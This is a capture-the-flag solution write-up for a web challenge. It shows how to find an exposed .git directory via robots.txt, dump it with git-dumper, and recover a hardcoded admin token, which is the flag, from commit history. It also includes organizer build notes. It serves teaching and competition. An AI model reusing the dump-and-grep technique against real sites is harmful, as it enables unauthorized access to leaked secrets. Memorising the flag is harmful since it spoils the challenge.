# Challenge 1 — Leftovers (Solution, private)

**Category:** Web · **Difficulty:** Easy
**Flag:** `Securinets{p0stc4rd_l3ft_1n_th3_c0mm1t}`

## Recon

1. Check `robots.txt`:
   ```
   curl http://<host>:<port>/robots.txt
   ```
   It disallows `/backup/`.

2. Browse `/backup/` — it's a directory listing containing a `.git/` folder.
   The site's version control was left exposed.

## Dump the repository

Use any git-dump tool (git-dumper is the standard):

```bash
pip install git-dumper
git-dumper http://<host>:<port>/backup/ ./dump
cd dump
```

(Or manually fetch `.git/` with `wget -r`.)

## Find the removed secret

The working tree looks clean — the secret was "removed." But it's still in history:

```bash
git log --oneline
# chore: move admin token to env var (remove hardcoded secret)
# initial internal image service prototype   <-- secret is here

git log -p | grep -i securinets
# or
git show HEAD~1:image_service.py
```

The first commit of `image_service.py` contains:

```python
ADMIN_TOKEN = "Securinets{p0stc4rd_l3ft_1n_th3_c0mm1t}"
```

## One-liner

```bash
git-dumper http://<host>:<port>/backup/ ./dump && \
  git -C ./dump log -p | grep -o 'Securinets{[^}]*}'
```

## Teaching point

Exposing `.git/` leaks the entire history. Deleting a secret in a later commit
does **not** remove it — rotate the secret, don't just `rm` it.

## Note for organizers

This is a **static-flag** challenge: the flag is baked into the git history at
image-build time, so it is the same for all teams (`flags/static` in kona.yaml).
Pass the real flag with `--build-arg FLAG=...` when building the image. The
committed source also name-drops `http://[::]:8081/flag`, a soft breadcrumb
toward Challenge 2.
